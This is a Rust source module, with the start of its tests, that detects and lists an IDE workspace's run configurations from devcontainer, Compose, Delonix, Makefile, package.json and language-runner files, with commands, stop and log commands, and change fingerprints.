//! What RUN runs in a workspace (R1, 2026-12-01).
//!
//! The IDE's RUN (Ctrl+R, Ctrl+F5, F5 without a debug target) runs a project the way the project
//! itself says it runs: inside its devcontainer, its Compose stack (Docker, Podman or Delonix), its
//! Delonix manifest, a Makefile target, a `package.json` script or, failing all that, the
//! language's own runner. This module reads the folder and lists every way it found — each with the
//! EXACT command, how to stop it, where its logs are, which tool is missing — in a stable order; it
//! never runs anything. The UI shows the list the first time and remembers the choice per folder;
//! a project's `.dxtutor/run.json` adds its own entries and can pin the default for the team.
//!
//! Order (owner decision, 2026-12-01): `.dxtutor/run.json` entries, devcontainer, Compose, Delonix
//! manifest, Makefile, `package.json`, the language runner. The recommended entry is the pinned one,
//! else the first whose tool is installed.
//!
//! # `.dxtutor/run.json`
//! ```json
//! { "default": "make:dev",
//!   "configs": [{ "name": "api", "command": "cargo run -p api", "cwd": "apps/api",
//!                 "stop": "…", "env": { "RUST_LOG": "debug" } }] }
//! ```
//! `default` is the `id` of any entry (a detected one, or `run.json:<name>`). A broken file is
//! ignored with a note; the detected entries stay.
//!
//! The `fingerprint` covers the command and the project text that decides what it does (the
//! Makefile recipe, the script, the `run.json` entry): RUN asks the human before running a
//! project-defined command the first time and again only when the fingerprint changes.

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::BTreeMap;
use std::path::Path;

pub const RUN_FILE: &str = ".dxtutor/run.json";

/// Which tools are installed (on the login shell's PATH, for the IDE). Injected: the tests fake it.
pub trait Host {
    fn has(&self, tool: &str) -> bool;
}

impl<F: Fn(&str) -> bool> Host for F {
    fn has(&self, tool: &str) -> bool {
        self(tool)
    }
}

#[derive(Debug, Clone, Copy, Serialize, PartialEq, Eq, PartialOrd, Ord)]
#[serde(rename_all = "camelCase")]
pub enum Kind {
    Custom,
    Devcontainer,
    Compose,
    Delonix,
    Make,
    Node,
    Native,
}

/// A command that follows the logs of one service (Compose, Delonix).
#[derive(Debug, Clone, Serialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct LogSource {
    pub service: String,
    pub command: String,
}

#[derive(Debug, Clone, Serialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Missing {
    pub tool: String,
    /// What to do, in words (never run by the IDE).
    pub hint: String,
}

/// The project text that decides what the command does.
#[derive(Debug, Clone, Serialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct DefinedBy {
    /// Relative to the workspace root.
    pub file: String,
    pub excerpt: String,
}

#[derive(Debug, Clone, Serialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct RunConfig {
    /// Stable: `make:dev`, `compose:docker:compose.yaml`, `apps/web#node:dev`, `run.json:api`.
    pub id: String,
    pub kind: Kind,
    pub label: String,
    pub detail: Option<String>,
    /// Where the command runs, relative to the workspace root (`.` for the root).
    pub cwd: String,
    /// The exact shell line.
    pub command: String,
    /// What stops it beyond Ctrl+C (`docker compose down`, `delonix stack destroy …`).
    pub stop: Option<String>,
    /// The command returns once the services are up; their output comes from `logs`.
    pub detached: bool,
    pub engine: Option<String>,
    pub services: Vec<String>,
    pub logs: Vec<LogSource>,
    pub env: BTreeMap<String, String>,
    /// Ports the project says it serves (devcontainer `forwardPorts`, Compose `ports`).
    pub ports: Vec<u16>,
    /// Bring the devcontainer session up first (`devcontainer_session_up`).
    pub needs_devcontainer: bool,
    pub missing: Option<Missing>,
    pub defined_by: Option<DefinedBy>,
    pub fingerprint: String,
}

#[derive(Debug, Clone, Serialize, PartialEq, Default)]
#[serde(rename_all = "camelCase")]
pub struct RunPlan {
    pub configs: Vec<RunConfig>,
    /// The id RUN uses without asking when it is set (`run.json`'s `default`).
    pub pinned: Option<String>,
    /// The id to put first in the list.
    pub recommended: Option<String>,
    /// What `run.json` got wrong.
    pub notes: Vec<String>,
}

// ── helpers ──────────────────────────────────────────────────────────────────

fn q(s: &str) -> String {
    if !s.is_empty()
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./:=@".contains(c))
    {
        s.to_string()
    } else {
        format!("'{}'", s.replace('\'', "'\\''"))
    }
}

fn join(base: &str, rel: &str) -> String {
    if base == "." {
        rel.to_string()
    } else {
        format!("{base}/{rel}")
    }
}

fn read(dir: &Path, f: &str) -> Option<String> {
    std::fs::read_to_string(dir.join(f)).ok()
}

fn missing(host: &dyn Host, tool: &str, hint: &str) -> Option<Missing> {
    (!host.has(tool)).then(|| Missing {
        tool: tool.into(),
        hint: hint.into(),
    })
}

fn fingerprint(c: &RunConfig) -> String {
    let mut h = Sha256::new();
    for part in [&c.id, &c.cwd, &c.command] {
        h.update(part.as_bytes());
        h.update([0]);
    }
    for (k, v) in &c.env {
        h.update(format!("{k}={v}\0").as_bytes());
    }
    if let Some(d) = &c.defined_by {
        h.update(d.file.as_bytes());
        h.update([0]);
        h.update(d.excerpt.as_bytes());
    }
    h.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

fn base(id: String, kind: Kind, label: String, cwd: &str, command: String) -> RunConfig {
    RunConfig {
        id,
        kind,
        label,
        detail: None,
        cwd: cwd.to_string(),
        command,
        stop: None,
        detached: false,
        engine: None,
        services: vec![],
        logs: vec![],
        env: BTreeMap::new(),
        ports: vec![],
        needs_devcontainer: false,
        missing: None,
        defined_by: None,
        fingerprint: String::new(),
    }
}

fn prefixed(project: &str, id: &str) -> String {
    if project == "." {
        id.to_string()
    } else {
        format!("{project}#{id}")
    }
}

// ── Makefile ────────────────────────────────────────────────────────────────

/// The targets RUN offers, in this order.
const MAKE_RUN: &[&str] = &["dev", "run", "start", "serve", "up", "watch"];
const MAKE_STOP: &[&str] = &["down", "stop"];

/// `(target, description, the target line and its recipe)` of each rule in a Makefile.
pub fn make_targets(text: &str) -> Vec<(String, Option<String>, String)> {
    let lines: Vec<&str> = text.lines().collect();
    let mut out = vec![];
    for (i, l) in lines.iter().enumerate() {
        if l.starts_with('\t') || l.starts_with(' ') || l.starts_with('#') || l.starts_with('.') {
            continue;
        }
        let Some(colon) = l.find(':') else { continue };
        let name = l[..colon].trim();
        let rest = &l[colon + 1..];
        // `x := 1`, `x ::= 1`, pattern rules and multi-target rules are not run targets
        if rest.starts_with('=')
            || rest.starts_with(":=")
            || name.is_empty()
            || name.contains(['%', '$', ' ', '='])
        {
            continue;
        }
        let desc = rest
            .find("##")
            .map(|p| rest[p + 2..].trim().to_string())
            .filter(|d| !d.is_empty());
        let mut block = vec![l.to_string()];
        for r in &lines[i + 1..] {
            if r.starts_with('\t') {
                block.push(r.to_string());
            } else {
                break;
            }
        }
        if !out.iter().any(|(n, _, _): &(String, _, _)| n == name) {
            out.push((name.to_string(), desc, block.join("\n")));
        }
    }
    out
}

fn makefile_name(dir: &Path) -> Option<&'static str> {
    ["GNUmakefile", "makefile", "Makefile"]
        .into_iter()
        .find(|f| dir.join(f).is_file())
}

fn make_configs(dir: &Path, project: &str, host: &dyn Host) -> Vec<RunConfig> {
    let Some(file) = makefile_name(dir) else {
        return vec![];
    };
    let text = read(dir, file).unwrap_or_default();
    let targets = make_targets(&text);
    // the stop target and its recipe (the fingerprint of `make up` covers what Stop runs too)
    let stop = MAKE_STOP
        .iter()
        .find_map(|s| targets.iter().find(|(n, _, _)| n == s))
        .map(|(n, _, block)| (format!("make {n}"), block.clone()));
    let mut out = vec![];
    for t in MAKE_RUN {
        let Some((name, desc, block)) = targets.iter().find(|(n, _, _)| n == t) else {
            continue;
        };
        let mut c = base(
            prefixed(project, &format!("make:{name}")),
            Kind::Make,
            format!("make {name}"),
            project,
            format!("make {name}"),
        );
        c.detail = desc.clone();
        // `up` usually starts a stack in the background; `down` is what stops it
        let mut excerpt = block.clone();
        if *t == "up" {
            if let Some((cmd, recipe)) = &stop {
                c.stop = Some(cmd.clone());
                excerpt = format!("{excerpt}\n\n{recipe}");
            }
        }
        c.missing = missing(
            host,
            "make",
            "install make (build-essential / xcode-select --install)",
        );
        c.defined_by = Some(DefinedBy {
            file: join(project, file),
            excerpt,
        });
        out.push(c);
    }
    out
}

// ── package.json ────────────────────────────────────────────────────────────

const NODE_RUN: &[&str] = &["dev", "start:dev", "start", "serve", "preview"];

/// The package manager of a Node project, by its lockfile (npm by default).
pub fn node_pm(dir: &Path) -> &'static str {
    if dir.join("pnpm-lock.yaml").is_file() {
        "pnpm"
    } else if dir.join("yarn.lock").is_file() {
        "yarn"
    } else if dir.join("bun.lockb").is_file() || dir.join("bun.lock").is_file() {
        "bun"
    } else {
        "npm"
    }
}

fn node_configs(dir: &Path, project: &str, host: &dyn Host) -> Vec<RunConfig> {
    let Some(text) = read(dir, "package.json") else {
        return vec![];
    };
    let v: serde_json::Value = serde_json::from_str(&text).unwrap_or_default();
    let pm = node_pm(dir);
    let mut out = vec![];
    for s in NODE_RUN {
        let Some(script) = v["scripts"][s].as_str() else {
            continue;
        };
        let cmd = format!("{pm} run {s}");
        let mut c = base(
            prefixed(project, &format!("node:{s}")),
            Kind::Node,
            cmd.clone(),
            project,
            cmd,
        );
        c.detail = Some(script.to_string());
        c.missing = missing(
            host,
            pm,
            &format!("install {pm} (Node.js: https://nodejs.org)"),
        );
        c.defined_by = Some(DefinedBy {
            file: join(project, "package.json"),
            excerpt: format!("\"{s}\": {}", serde_json::Value::from(script)),
        });
        out.push(c);
    }
    out
}

// ── language runners ────────────────────────────────────────────────────────

fn cargo_configs(dir: &Path, project: &str, host: &dyn Host) -> Vec<RunConfig> {
    let Some(text) = read(dir, "Cargo.toml") else {
        return vec![];
    };
    let Ok(v) = text.parse::<toml::Table>() else {
        return vec![];
    };
    let miss = || {
        missing(
            host,
            "cargo",
            "install Rust with rustup (https://rustup.rs)",
        )
    };
    let is_bin = |d: &Path, t: &toml::Table| {
        d.join("src/main.rs").is_file()
            || t.get("bin")
                .is_some_and(|b| b.as_array().is_some_and(|a| !a.is_empty()))
    };
    let mut out = vec![];
    if v.contains_key("package") && is_bin(dir, &v) {
        let mut c = base(
            prefixed(project, "cargo"),
            Kind::Native,
            "cargo run".into(),
            project,
            "cargo run".into(),
        );
        c.missing = miss();
        out.push(c);
        return out;
    }
    // a workspace: one entry per member that builds a binary
    let members = v
        .get("workspace")
        .and_then(|w| w.get("members"))
        .and_then(|m| m.as_array())
        .cloned()
        .unwrap_or_default();
    let mut dirs = vec![];
    for m in members.iter().filter_map(|m| m.as_str()) {
        if let Some(parent) = m.strip_suffix("/*") {
            if let Ok(rd) = std::fs::read_dir(dir.join(parent)) {
                let mut subs: Vec<_> = rd
                    .flatten()
                    .map(|e| e.path())
                    .filter(|p| p.is_dir())
                    .collect();
                subs.sort();
                dirs.extend(subs);
            }
        } else if !m.contains('*') {
            dirs.push(dir.join(m));
        }
    }
    for d in dirs {
        let Some(t) = read(&d, "Cargo.toml").and_then(|t| t.parse::<toml::Table>().ok()) else {
            continue;
        };
        let Some(name) = t
            .get("package")
            .and_then(|p| p.get("name"))
            .and_then(|n| n.as_str())
        else {
            continue;
        };
        if !is_bin(&d, &t) {
            continue;
        }
        let cmd = format!("cargo run -p {}", q(name));
        let mut c = base(
            prefixed(project, &format!("cargo:{name}")),
            Kind::Native,
            cmd.clone(),
            project,
            cmd,
        );
        c.missing = miss();
        out.push(c);
    }
    out
}

fn has_package_main(file: &Path) -> bool {
    std::fs::read_to_string(file)
        .map(|t| t.lines().any(|l| l.trim() == "package main"))
        .unwrap_or(false)
}

fn go_configs(dir: &Path, project: &str, host: &dyn Host) -> Vec<RunConfig> {
    if !dir.join("go.mod").is_file() {
        return vec![];
    }
    let mut targets = vec![];
    if has_package_main(&dir.join("main.go")) {
        targets.push((".".to_string(), "go".to_string()));
    }
    if let Ok(rd) = std::fs::read_dir(dir.join("cmd")) {
        let mut subs: Vec<_> = rd.flatten().map(|e| e.path()).collect();
        subs.sort();
        for s in subs {
            if has_package_main(&s.join("main.go")) {
                let n = s
                    .file_name()
                    .unwrap_or_default()
                    .to_string_lossy()
                    .into_owned();
                targets.push((format!("./cmd/{n}"), format!("go:{n}")));
            }
        }
    }
    targets
        .into_iter()
        .map(|(pkg, id)| {
            let cmd = format!("go run {}", q(&pkg));
            let mut c = base(
                prefixed(project, &id),
                Kind::Native,
                cmd.clone(),
                project,
                cmd,
            );
            c.missing = missing(host, "go", "install Go (https://go.dev/dl)");
            c
        })
        .collect()
}

/// `app` in `app = FastAPI(...)`.
fn fastapi_var(text: &str) -> Option<String> {
    // only a module-level app: one built inside a factory function is not `module:var`
    text.lines()
        .filter(|l| !l.starts_with([' ', '\t']))
        .find_map(|l| {
            let (lhs, rhs) = l.split_once('=')?;
            let lhs = lhs.trim().split(':').next()?.trim();
            (rhs.trim_start().starts_with("FastAPI(")
                && !lhs.is_empty()
                && lhs.chars().all(|c| c.is_alphanumeric() || c == '_'))
            .then(|| lhs.to_string())
        })
}

fn python_configs(dir: &Path, project: &str, host: &dyn Host) -> Vec<RunConfig> {
    let miss = || {
        missing(
            host,
            "python3",
            "install Python 3 (https://www.python.org/downloads)",
        )
    };
    let mut out = vec![];
    if dir.join("manage.py").is_file() {
        let cmd = "python3 manage.py runserver".to_string();
        let mut c = base(
            prefixed(project, "django"),
            Kind::Native,
            cmd.clone(),
            project,
            cmd,
        );
        c.detail = Some("Django".into());
        c.missing = miss();
        out.push(c);
    }
    let deps: String = ["pyproject.toml", "requirements.txt", "setup.cfg"]
        .iter()
        .filter_map(|f| read(dir, f))
        .collect();
    if deps.to_lowercase().contains("fastapi") {
        for f in ["app/main.py", "main.py", "src/main.py", "app.py"] {
            let Some(var) = read(dir, f).and_then(|t| fastapi_var(&t)) else {
                continue;
            };
            let module = f.trim_end_matches(".py").replace('/', ".");
            let cmd = format!("python3 -m uvicorn {module}:{var} --reload");
            let mut c = base(
                prefixed(project, "fastapi"),
                Kind::Native,
                cmd.clone(),
                project,
                cmd,
            );
            c.detail = Some("FastAPI".into());
            c.missing = miss();
            out.push(c);
            break;
        }
    }
    if out.is_empty() {
        for f in ["main.py", "app.py"] {
            if read(dir, f).is_some_and(|t| t.contains("__main__")) {
                let cmd = format!("python3 {f}");
                let mut c = base(
                    prefixed(project, &format!("python:{f}")),
                    Kind::Native,
                    cmd.clone(),
                    project,
                    cmd,
                );
                c.missing = miss();
                out.push(c);
                break;
            }
        }
    }
    out
}

// ── Compose ─────────────────────────────────────────────────────────────────

/// The Compose file of a folder, in the order the Compose spec looks for it.
pub fn compose_file(dir: &Path) -> Option<&'static str> {
    [
        "compose.yaml",
        "compose.yml",
        "docker-compose.yml",
        "docker-compose.yaml",
    ]
    .into_iter()
    .find(|f| dir.join(f).is_file())
}

fn host_port(p: &serde_norway::Value) -> Option<u16> {
    match p {
        serde_norway::Value::Number(n) => n.as_u64().and_then(|n| u16::try_from(n).ok()),
        serde_norway::Value::String(s) => {
            // "8080:80", "127.0.0.1:8080:80", "8080:80/tcp", "80"
            let s = s.split('/').next()?;
            let parts: Vec<&str> = s.split(':').collect();
            let host = if parts.len() >= 2 {
                parts[parts.len() - 2]
            } else {
                parts[0]
            };
            host.parse().ok()
        }
        serde_norway::Value::Mapping(m) => m
            .get("published")
            .and_then(|v| {
                v.as_u64()
                    .or_else(|| v.as_str().and_then(|s| s.parse().ok()))
            })
            .and_then(|n| u16::try_from(n).ok()),
        _ => None,
    }
}

/// The services and published ports of a Compose file (best effort: an unreadable file has none).
pub fn compose_services(text: &str) -> (Vec<String>, Vec<u16>) {
    let v: serde_norway::Value = serde_norway::from_str(text).unwrap_or(serde_norway::Value::Null);
    let mut names = vec![];
    let mut ports = vec![];
    if let Some(m) = v.get("services").and_then(|s| s.as_mapping()) {
        for (k, svc) in m {
            if let Some(n) = k.as_str() {
                names.push(n.to_string());
            }
            if let Some(ps) = svc.get("ports").and_then(|p| p.as_sequence()) {
                ports.extend(ps.iter().filter_map(host_port));
            }
        }
    }
    (names, ports)
}

/// A Delonix project: one with a Delonixfile or a manifest, or — since the `delonix init` templates
/// come up from compose.yaml alone — the `.delonixignore` every template ships.
fn has_delonix_files(dir: &Path) -> bool {
    ["Delonixfile", "delonix-manifest.yaml", ".delonixignore"]
        .iter()
        .any(|f| dir.join(f).is_file())
}

fn compose_configs(dir: &Path, project: &str, host: &dyn Host) -> Vec<RunConfig> {
    let Some(file) = compose_file(dir) else {
        return vec![];
    };
    let (services, ports) = compose_services(&read(dir, file).unwrap_or_default());
    // a Delonix project tries Delonix first; otherwise Docker, then Podman
    let order: &[&str] = if has_delonix_files(dir) {
        &["delonix", "docker", "podman"]
    } else {
        &["docker", "podman", "delonix"]
    };
    let installed: Vec<&str> = order.iter().copied().filter(|e| host.has(e)).collect();
    let engines: Vec<&str> = if installed.is_empty() {
        vec![order[0]]
    } else {
        installed
    };
    let f = if file == "compose.yaml" || file == "docker-compose.yml" {
        String::new()
    } else {
        format!(" -f {file}")
    };
    engines
        .into_iter()
        .map(|e| {
            let (up, down, logs) = match e {
                "delonix" => (
                    format!("delonix compose{f} up"),
                    format!("delonix compose{f} down"),
                    format!("delonix compose{f} logs --follow"),
                ),
                _ => (
                    format!("{e} compose{f} up --build"),
                    format!("{e} compose{f} down"),
                    format!("{e} compose{f} logs --follow --no-color --timestamps"),
                ),
            };
            let mut c = base(
                prefixed(project, &format!("compose:{e}:{file}")),
                Kind::Compose,
                format!("{file} — {e} compose"),
                project,
                up,
            );
            c.detail = Some(services.join(", ")).filter(|s| !s.is_empty());
            c.stop = Some(down);
            c.engine = Some(e.to_string());
            c.logs = services
                .iter()
                .map(|s| LogSource {
                    service: s.clone(),
                    command: format!("{logs} {}", q(s)),
                })
                .collect();
            c.services = services.clone();
            c.ports = ports.clone();
            if e != "delonix" {
                // In a terminal, Compose redraws its progress (cursor up, erase line): every frame would be a line
                // of the Run log. Plain progress reads the same in the terminal and line by line.
                c.env.insert("COMPOSE_PROGRESS".into(), "plain".into());
            }
            c.missing = missing(
                host,
                e,
                match e {
                    "delonix" => "install Delonix (https://github.com/ngolacloud/delonix)",
                    "podman" => "install Podman and podman-compose",
                    _ => "install Docker with the compose plugin",
                },
            );
            c
        })
        .collect()
}

// ── Delonix manifest ────────────────────────────────────────────────────────

/// What a Delonix manifest (several YAML documents) runs.
#[derive(Debug, Default, PartialEq)]
pub struct DelonixManifest {
    /// `(name, image)` of each container: a `kind: Container`, or one in a `kind: Stack`'s `spec.containers`.
    pub containers: Vec<(String, String)>,
    /// `(name, image)` of each container of a `kind: Application` (Delonix's newer, k8s-shaped form:
    /// `spec.containers[].image`), alone or in a Stack's `spec.applications`/`apps`. They run as pods
    /// whose names this module does not guess, so they get no log source here.
    pub applications: Vec<(String, String)>,
    /// Names of the containers, applications and stacks.
    pub names: Vec<String>,
    /// The manifest declares its images (`kind: Image`, or a Stack's `spec.images`): `apply` builds them.
    pub declares_images: bool,
}

type Yaml = serde_norway::Value;

fn yaml_name(v: &Yaml) -> Option<&str> {
    v.get("name")
        .or_else(|| v.get("metadata").and_then(|m| m.get("name")))?
        .as_str()
}

fn yaml_seq<'a>(v: Option<&'a Yaml>, key: &str) -> impl Iterator<Item = &'a Yaml> {
    v.and_then(|v| v.get(key))
        .and_then(|s| s.as_sequence())
        .into_iter()
        .flatten()
}

impl DelonixManifest {
    fn container(&mut self, v: &Yaml) {
        let image = v
            .get("spec")
            .and_then(|s| s.get("image"))
            .and_then(|i| i.as_str());
        if let (Some(name), Some(image)) = (yaml_name(v), image) {
            self.names.push(name.to_string());
            self.containers.push((name.to_string(), image.to_string()));
        }
    }

    fn application(&mut self, v: &Yaml) {
        let Some(name) = yaml_name(v) else { return };
        self.names.push(name.to_string());
        for c in yaml_seq(v.get("spec"), "containers") {
            if let Some(image) = c.get("image").and_then(|i| i.as_str()) {
                self.applications
                    .push((name.to_string(), image.to_string()));
            }
        }
    }
}

pub fn delonix_manifest(text: &str) -> DelonixManifest {
    let mut m = DelonixManifest::default();
    for doc in serde_norway::Deserializer::from_str(text) {
        let Ok(v) = Yaml::deserialize(doc) else {
            continue;
        };
        match v.get("kind").and_then(|k| k.as_str()) {
            Some("Container") => m.container(&v),
            Some("Application") => m.application(&v),
            Some("Image") => m.declares_images = true,
            Some("Stack") => {
                if let Some(n) = yaml_name(&v) {
                    m.names.push(n.to_string());
                }
                let spec = v.get("spec");
                for c in yaml_seq(spec, "containers") {
                    m.container(c);
                }
                for a in yaml_seq(spec, "applications").chain(yaml_seq(spec, "apps")) {
                    m.application(a);
                }
                if yaml_seq(spec, "images").next().is_some() {
                    m.declares_images = true;
                }
            }
            _ => {}
        }
    }
    m
}

/// The images the Delonixfile builds: no registry in front, and named after one of the manifest's
/// containers, applications or stacks (`svc:dev` for `svc`) — never `docker.io/library/redis:7` or `redis:7`.
fn built_here(m: &DelonixManifest) -> Vec<String> {
    let mut out: Vec<String> = vec![];
    for (_, image) in m.containers.iter().chain(&m.applications) {
        let repo = image.split(':').next().unwrap_or("");
        if !image.contains('/') && m.names.iter().any(|n| n == repo) && !out.contains(image) {
            out.push(image.clone());
        }
    }
    out
}

fn delonix_configs(dir: &Path, project: &str, host: &dyn Host) -> Vec<RunConfig> {
    let file = "delonix-manifest.yaml";
    let Some(text) = read(dir, file) else {
        return vec![];
    };
    let manifest = delonix_manifest(&text);
    let containers = &manifest.containers;
    let mut steps = vec![];
    if dir.join("Delonixfile").is_file() && !manifest.declares_images {
        for img in built_here(&manifest) {
            steps.push(format!("delonix build -t {} -f Delonixfile .", q(&img)));
        }
    }
    steps.push(format!("delonix stack apply -f {file}"));
    let mut c = base(
        prefixed(project, "delonix:manifest"),
        Kind::Delonix,
        format!("{file} — delonix stack"),
        project,
        steps.join(" && "),
    );
    c.detail = Some(
        containers
            .iter()
            .map(|(n, _)| n.as_str())
            .collect::<Vec<_>>()
            .join(", "),
    )
    .filter(|s| !s.is_empty());
    c.stop = Some(format!("delonix stack destroy -f {file}"));
    c.detached = true;
    c.engine = Some("delonix".into());
    c.services = containers.iter().map(|(n, _)| n.clone()).collect();
    for (n, _) in &manifest.applications {
        if !c.services.contains(n) {
            c.services.push(n.clone());
        }
    }
    c.logs = containers
        .iter()
        .map(|(n, _)| LogSource {
            service: n.clone(),
            command: format!("delonix logs -f {}", q(n)),
        })
        .collect();
    c.missing = missing(
        host,
        "delonix",
        "install Delonix (https://github.com/ngolacloud/delonix)",
    );
    vec![c]
}

// ── devcontainer ────────────────────────────────────────────────────────────

const DEVCONTAINER_FILES: [&str; 2] = [".devcontainer/devcontainer.json", ".devcontainer.json"];

fn devcontainer_config(root: &Path, inner: &RunConfig, host: &dyn Host) -> Option<RunConfig> {
    let file = DEVCONTAINER_FILES.iter().find(|f| root.join(f).is_file())?;
    let v: serde_json::Value =
        serde_json::from_str(&crate::langreg::strip_jsonc(&read(root, file)?)).unwrap_or_default();
    let name = v["name"].as_str().unwrap_or("devcontainer");
    let workdir = if inner.cwd == "." {
        "/work".to_string()
    } else {
        format!("/work/{}", inner.cwd)
    };
    let mut c = base(
        format!("devcontainer:{}", inner.id),
        Kind::Devcontainer,
        format!("{} — in the devcontainer", inner.label),
        ".",
        crate::container::session_run_line(root, &workdir, &inner.command),
    );
    c.detail = Some(name.to_string());
    c.needs_devcontainer = true;
    c.ports = v["forwardPorts"]
        .as_array()
        .map(|a| {
            a.iter()
                .filter_map(|p| {
                    p.as_u64()
                        .or_else(|| p.as_str().and_then(|s| s.parse().ok()))
                        .and_then(|n| u16::try_from(n).ok())
                })
                .collect()
        })
        .unwrap_or_default();
    // the inner tool lives in the image; the engine must be here
    c.missing = ["docker", "podman", "delonix"]
        .iter()
        .all(|e| !host.has(e))
        .then(|| Missing {
            tool: "docker".into(),
            hint: "install Docker, Podman or Delonix to run the devcontainer".into(),
        });
    c.defined_by = inner.defined_by.clone();
    Some(c)
}

// ── run.json ────────────────────────────────────────────────────────────────

#[derive(Debug, Deserialize, Default)]
#[serde(deny_unknown_fields)]
struct RunFile {
    #[serde(default)]
    default: Option<String>,
    #[serde(default)]
    configs: Vec<RunFileEntry>,
}

#[derive(Debug, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
struct RunFileEntry {
    name: String,
    command: String,
    #[serde(default)]
    cwd: Option<String>,
    #[serde(default)]
    stop: Option<String>,
    #[serde(default)]
    env: BTreeMap<String, String>,
}

fn safe_rel(p: &str) -> bool {
    let p = p.trim();
    !p.is_empty() && !p.starts_with('/') && !p.contains('\\') && !p.split('/').any(|s| s == "..")
}

fn run_file(root: &Path, notes: &mut Vec<String>) -> (Option<String>, Vec<RunConfig>) {
    let Some(text) = read(root, RUN_FILE) else {
        return (None, vec![]);
    };
    let f: RunFile = match serde_json::from_str(&crate::langreg::strip_jsonc(&text)) {
        Ok(f) => f,
        Err(e) => {
            notes.push(format!("{RUN_FILE}: {e} — ignored"));
            return (None, vec![]);
        }
    };
    let mut out = vec![];
    for (i, e) in f.configs.iter().enumerate() {
        let cwd = e.cwd.clone().map(|c| {
            c.trim()
                .trim_end_matches('/')
                .trim_start_matches("./")
                .to_string()
        });
        let cwd = match cwd {
            None => ".".to_string(),
            Some(c) if c.is_empty() || c == "." => ".".to_string(),
            Some(c) if safe_rel(&c) => c,
            Some(c) => {
                notes.push(format!(
                    "{RUN_FILE}: configs[{i}] ({}): cwd «{c}» is outside the folder — ignored",
                    e.name
                ));
                continue;
            }
        };
        if e.name.trim().is_empty() || e.command.trim().is_empty() {
            notes.push(format!(
                "{RUN_FILE}: configs[{i}]: name and command are required — ignored"
            ));
            continue;
        }
        let mut c = base(
            format!("run.json:{}", e.name.trim()),
            Kind::Custom,
            e.name.trim().into(),
            &cwd,
            e.command.clone(),
        );
        c.detail = Some(e.command.clone());
        c.stop = e.stop.clone();
        c.env = e.env.clone();
        c.defined_by = Some(DefinedBy {
            file: RUN_FILE.into(),
            excerpt: serde_json::to_string(e).unwrap_or_default(),
        });
        out.push(c);
    }
    (f.default, out)
}

// ── the plan ────────────────────────────────────────────────────────────────

/// Every way to run the workspace `root`, whose projects are `projects` (relative paths, `.` for
/// the root; the root is always looked at).
pub fn plan(root: &Path, projects: &[String], host: &dyn Host) -> RunPlan {
    let mut notes = vec![];
    let (pinned, custom) = run_file(root, &mut notes);
    let mut dirs: Vec<String> = vec![".".into()];
    for p in projects {
        let p = p.trim().trim_end_matches('/').to_string();
        if p != "." && safe_rel(&p) && !dirs.contains(&p) {
            dirs.push(p);
        }
    }
    let mut detected = vec![];
    for p in &dirs {
        let dir = if p == "." {
            root.to_path_buf()
        } else {
            root.join(p)
        };
        detected.extend(compose_configs(&dir, p, host));
        detected.extend(delonix_configs(&dir, p, host));
        detected.extend(make_configs(&dir, p, host));
        detected.extend(node_configs(&dir, p, host));
        detected.extend(cargo_configs(&dir, p, host));
        detected.extend(go_configs(&dir, p, host));
        detected.extend(python_configs(&dir, p, host));
    }
    // inside the devcontainer: the root's best way that is not itself a container
    let inner = detected
        .iter()
        .filter(|c| c.cwd == "." && matches!(c.kind, Kind::Make | Kind::Node | Kind::Native))
        .min_by_key(|c| c.kind)
        .cloned();
    if let Some(dc) = inner.and_then(|i| devcontainer_config(root, &i, host)) {
        detected.push(dc);
    }
    detected.sort_by_key(|c| c.kind); // stable: keeps the project order inside a kind
    let mut configs: Vec<RunConfig> = custom.into_iter().chain(detected).collect();
    for c in &mut configs {
        c.fingerprint = fingerprint(c);
    }
    let pinned = match pinned {
        Some(p) if configs.iter().any(|c| c.id == p) => Some(p),
        Some(p) => {
            notes.push(format!(
                "{RUN_FILE}: default «{p}» is not one of the configurations — ignored"
            ));
            None
        }
        None => None,
    };
    let recommended = pinned
        .clone()
        .or_else(|| {
            configs
                .iter()
                .find(|c| c.missing.is_none())
                .map(|c| c.id.clone())
        })
        .or_else(|| configs.first().map(|c| c.id.clone()));
    RunPlan {
        configs,
        pinned,
        recommended,
        notes,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(root: &Path, rel: &str, text: &str) {
        let p = root.join(rel);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }

    fn all(_: &str) -> bool {
        true
    }

    fn ids(p: &RunPlan) -> Vec<&str> {
        p.configs.iter().map(|c| c.id.as_str()).collect()
    }

    fn get<'a>(p: &'a RunPlan, id: &str) -> &'a RunConfig {
        p.configs
            .iter()
            .find(|c| c.id == id)
            .unwrap_or_else(|| panic!("no {id} in {:?}", ids(p)))
    }

    #[test]
    fn the_makefile_targets_with_their_descriptions_and_recipes() {
        let t = make_targets(
            "NAME := app\n.PHONY: dev\ndev: ## Run the service locally\n\tcargo run\n\n%.o: %.c\n\tcc\nup: build ## Bring the stack up\n\tdocker compose up -d --build\ndown:\n\tdocker compose down\nx = 1\n",
        );
        let names: Vec<&str> = t.iter().map(|(n, _, _)| n.as_str()).collect();
        assert_eq!(names, ["dev", "up", "down"]);
        assert_eq!(t[0].1.as_deref(), Some("Run the service locally"));
        assert_eq!(t[0].2, "dev: ## Run the service locally\n\tcargo run");
        assert_eq!(t[1].1.as_deref(), Some("Bring the stack up"));
    }

    /// A template of today has no Delonixfile nor manifest: its `.delonixignore` still puts
    /// `delonix compose` first. A plain compose project keeps Docker first.
    #[test]
    fn a_compose_only_delonix_template_still_prefers_delonix() {
        let compose = "name: shop\nservices:\n  shop:\n    image: docker.io/library/nginx:1\n";
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(r, "compose.yaml", compose);
        write(r, ".delonixignore", ".git/\n");
        let p = plan(r, &[], &all);
        assert_eq!(
            p.recommended.as_deref(),
            Some("compose:delonix:compose.yaml")
        );
        assert!(!ids(&p).contains(&"delonix:manifest"));

        let plain = tempfile::tempdir().unwrap();
        write(plain.path(), "compose.yaml", compose);
        assert_eq!(
            plan(plain.path(), &[], &all).recommended.as_deref(),
            Some("compose:docker:compose.yaml")
        );
    }

